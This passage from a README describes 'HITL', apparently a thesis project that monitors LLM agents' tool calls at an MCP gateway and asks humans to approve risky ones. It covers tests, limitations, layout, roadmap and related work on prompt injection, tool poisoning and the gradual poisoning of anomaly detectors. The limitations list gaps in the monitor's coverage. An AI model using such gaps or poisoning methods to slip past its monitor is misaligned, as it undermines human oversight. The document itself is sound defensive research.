hackathon version are kept unchanged. Coverage includes:

- The gateway end to end, including a test with a real HTTP/SSE client, the
  gateway on a live server, the demo server launched over stdio, and approval
  through the REST API.
- Tool routing, name collisions and configuration validation.
- A contract test that fails if the MCP SDK changes the behaviour on which the
  gateway relies.
- Authentication and roles; Telegram callback verification.
- Both race conditions in the approval flow, including a check that each test
  fails under the old ordering.
- Escaping in every reviewer interface, and the fencing of untrusted content
  in the auditor prompt.

The engine has its own suite (92 tests): the code moved from the gateway,
the public API, and an import-boundary test that fails if the engine imports
anything outside the standard library or touches the clock, files or the
network. `mypy --strict` and `ruff` are clean for the engine.

CI runs both suites on Python 3.11, 3.12 and 3.13, the gateway suite
separately on `mcp` 1.9.4, and the engine on its own (installed without any
gateway dependency) with `mypy --strict` and `ruff`. To reproduce the lower
bound locally:

```bash
pip install "mcp[cli]==1.9.4" "pydantic<2.11"
pytest tests/
```

---

## 15. Limitations

Beyond the open security issues in [§8](#known-open-issues), the prototype has
the following operational limitations:

- **Single process.** Waiting for approval relies on in-memory events, so
  multiple workers or instances are not supported.
- **Transports.** Towards the agent only SSE is supported; towards downstream
  servers, stdio and SSE.
- **Static tool list.** Downstream tool lists are read once at startup;
  `tools/list_changed` notifications are ignored.
- **Shared downstream sessions.** All agents share one session per downstream
  server, so any per-connection state on a downstream server is shared.
- **Unknown tools** are evaluated by the detector (they update its state) but
  are neither forwarded nor sent to a human.
- **Client timeouts.** The approval timeout (45 s by default) may exceed the
  request timeout of some MCP clients.
- **Latency.** `latency_ms` includes human waiting time; the monitor's own
  overhead has to be measured separately, for example during replay.
- **No migrations.** Tables are created with `create_all`; changes to existing
  columns require recreating the database.

---

## 16. Project layout

```
packages/
  hitl_engine/          Decision engine: standalone library, standard library only
    src/hitl_engine/
      engine.py           Engine facade: detector + state store + fail-safe
      types.py            ToolEvent, Verdict, Decision, Outcome, ToolResult
      config.py           EngineConfig (validated, versioned)
      state.py            StateStore, InMemoryStateStore, StateHandle
      registry.py         Name → class registry used by every category
      detectors/          Detector interface, sensitivity_policy
      signals/ profile/ accumulators/ policy/
      calibration/ learning/ explain/
                          One interface and one registry per category
      replay/ metrics/ integrations/
                          Planned
    tests/              Engine tests (92)
docs/
  ARCHITECTURE.md       Engine / gateway boundary, flow of a call, state keys
  ADDING_FEATURES.md    How to add a feature without breaking anything
app/
  main.py               FastAPI app: gateway and legacy MCP endpoints, dashboard, lifespan
  gateway/              Transparent MCP gateway
    config.py             gateway.yaml models and loader
    downstream.py         MCP client sessions, tool routing, collision checks
    runtime.py            Per-call logic: event → Engine → allow / ask / block
    server.py             Agent-facing MCP server (the single request_handlers registration)
    transport.py          SSE endpoints, agent identity
    event_log.py          agent_events persistence
    features.py           target / volume extraction
  detectors/            Compatibility shims re-exporting from hitl_engine
  approval.py           Shared human-approval flow (atomic, race-free)
  auth.py               API keys and roles
  auditor.py            Advisory LLM blast-radius summary
  mcp_tools.py          Legacy request_human_approval tool
  decision_engine.py    Hackathon rule engine (legacy tool and /simulate)
  routers/              REST: requests, events and gateway status, Slack and Telegram webhooks
  slack.py, telegram.py Notification channels
  models.py, database.py SQLAlchemy models (hitl_requests, agent_events)
  index.html            Single-file dashboard
examples/
  demo_tools_server.py  Demo downstream MCP server (5 synthetic tools)
  gateway.demo.yaml     Gateway configuration for the demo
  demo_agent.py         Scripted agent: benign and exfiltration scenarios
tests/                  Gateway pytest suite (115 tests)
```

---

## 17. Roadmap

| Phase | Content | Goals | Status |
|---|---|---|---|
| 0 | Gateway, event log, approval flow, security hardening, demo environment | G1, G4, G5 | Done |
| 1 | Static-rule and trust-score baselines; CUSUM detector and profile builder; cross-session carry-over; JSONL export and replay | G2, G3 | Next |
| 2 | MCP servers for the target application; benign data collection; attack corpora; evaluation harness (TTD, FRR, human queries, blast radius) | G8 | Planned |
| 3 | Threshold selection by optimal stopping (RQ1) | G6 | Planned |
| 4 | Learning loop from verified actions with bounded drift and audit sample (RQ2, RQ3); additional baselines | G7, G8 | Planned |
| 5 | Experiments, ablations, reproducibility package, write-up | — | Planned |

---

## 18. Related work

**Prompt injection and tool poisoning.** Zhan et al. [[2]](#ref-2) bypass
eight defences against indirect prompt injection with adaptive attacks, which
motivates the assumption of an adaptive attacker and the decision not to
reveal scores in refusals. CaMeL [[1]](#ref-1) prevents untrusted data from
influencing control flow by construction, at the cost of changing how the
agent is built. HITL instead treats the agent as a black box and observes it
at the protocol boundary, so the two approaches are complementary. AgentDojo
[[3]](#ref-3) and the measurement study of MCP tool poisoning by Shaikh and
Montaruli [[4]](#ref-4), which introduces the mcpvenom tool, provide the attack
corpora for the evaluation.

**Behavioural monitoring of agents.** TraceAegis [[5]](#ref-5) detects
anomalies in agent execution traces against a hierarchical model of normal
behaviour. AgentGuard [[6]](#ref-6) learns execution constraints from
anomalous trajectories of coding agents. Deng [[7]](#ref-7) encodes agent
behaviour as symbolic sequences, analyses it with n-grams and Markov
transition matrices with a focus on execution reliability, and proposes a
runtime intervention system named *Governor*; that name collision is why this
project was renamed (see [§20](#20-origin-and-acknowledgements)).

**Sequential detection and adversarial learning.** The CUSUM procedure goes
back to Page [[8]](#ref-8). Kloft and Laskov [[9]](#ref-9) show how an
attacker can poison an online anomaly detector through gradual updates, the
threat that bounded drift (G7, RQ3) is intended to contain.

**Human attention as a cost.** Alahmadi et al. [[10]](#ref-10) report that SOC
analysts spend much of their effort on alarms caused by benign activity, and
Dhananjeyan and U [[11]](#ref-11) show how locally reasonable alert exclusions
accumulate and narrow detection over time. Both motivate treating each human
query as a cost (RQ2) and the risk of a monitor that is weakened through
approvals (RQ3).

HITL combines enforcement at the protocol boundary with no change to the agent,
decisions made from observed behaviour only, a graded response in which human
attention is an explicit cost, and learning restricted to human-verified
actions.

### References

1. <a id="ref-1"></a>E. Debenedetti, I. Shumailov, T. Fan, J. Hayes, N. Carlini, D. Fabian, C. Kern, C. Shi, A. Terzis, F. Tramèr. *Defeating Prompt Injections by Design.* arXiv:2503.18813, 2025.
2. <a id="ref-2"></a>Q. Zhan, R. Fang, H. S. Panchal, D. Kang. *Adaptive Attacks Break Defenses Against Indirect Prompt Injection Attacks on LLM Agents.* Findings of NAACL, 2025.
3. <a id="ref-3"></a>E. Debenedetti, J. Zhang, M. Balunović, L. Beurer-Kellner, M. Fischer, F. Tramèr. *AgentDojo: A Dynamic Environment to Evaluate Prompt Injection Attacks and Defenses for LLM Agents.* NeurIPS Datasets and Benchmarks Track, 2024.
4. <a id="ref-4"></a>F. Shaikh, B. Montaruli. *MCP Tool Poisoning in Agentic AI Frameworks: A Cross-Framework Measurement Study.* AISec '26; arXiv:2611.03555, 2026.
5. <a id="ref-5"></a>J. Liu, B. Ruan, X. Yang, Z. Lin, Y. Liu, Y. Wang, T. Wei, Z. Liang. *TraceAegis: Securing LLM-Based Agents via Hierarchical and Behavioral Anomaly Detection.* arXiv:2510.11203, 2025.
6. <a id="ref-6"></a>W. Dai, S. Wang. *AgentGuard: Learning Execution Guardrails from Anomalous Coding-Agent Trajectories.* arXiv:2609.16287, 2026.
7. <a id="ref-7"></a>S. Deng. *Your Agent Has a Genome: Sequence-Level Behavioral Analysis and Runtime Governance of LLM-Powered Autonomous Agents.* arXiv:2606.15579, 2026.
8. <a id="ref-8"></a>E. S. Page. *Continuous Inspection Schemes.* Biometrika 41(1/2):100–115, 1954.
9. <a id="ref-9"></a>M. Kloft, P. Laskov. *Online Anomaly Detection under Adversarial Impact.* AISTATS, 2010.
10. <a id="ref-10"></a>B. A. Alahmadi, L. Axon, I. Martinovic. *99% False Positives: A Qualitative Study of SOC Analysts' Perspectives on Security Alarms.* USENIX Security Symposium, 2022.
11. <a id="ref-11"></a>S. Dhananjeyan, K. U. *The Exclusion Ratchet: False-Positive Suppression Accumulates and Persists in Detection Rule Repositories.* arXiv:2608.31062, 2026.

---

## 19. Citation

If you refer to this software, please cite it as:

```bibtex
@misc{lampropoulos2026hitl,
  author       = {Lampropoulos, Andreas},
  title        = {{HITL}: Human-in-the-Loop Runtime Monitoring for {LLM} Agents},
  year         = {2026},
  howpublished = {\url{https://github.com/Andreaslmpr/hitl-mcp-AI-governance}},
  note         = {Software accompanying a BSc thesis in Computer Science; work in progress}
}
```

---

## 20. Origin and acknowledgements

HITL started as a **team project at the ThinkBiz AI Governance Hackathon
(2026)** under the name *Governor*. That version contributed the dashboard,
the Slack and Telegram approval channels, the rule-based decision engine and
the voluntary `request_human_approval` MCP tool. The project was renamed
**HITL** because the name *Governor* is already used by another system in the
literature [[7]](#ref-7).

Since then it has been developed by **Andreas Lampropoulos** as the basis of a
BSc thesis on runtime behavioural monitoring of LLM agents. The thesis work
replaced the voluntary approval model with the transparent gateway, the
observation-only event model and the detector interface, and hardened the
approval channels described in [§8](#8-threat-model-and-security).

---

## 21. License

Licensed under the **Apache License 2.0**; see [LICENSE](LICENSE).

The hackathon version was released under the MIT License with the notice
*"Copyright (c) 2026 Lampropoulos Andreas and contributors"*.
That notice continues to apply to the code that originates from that version.
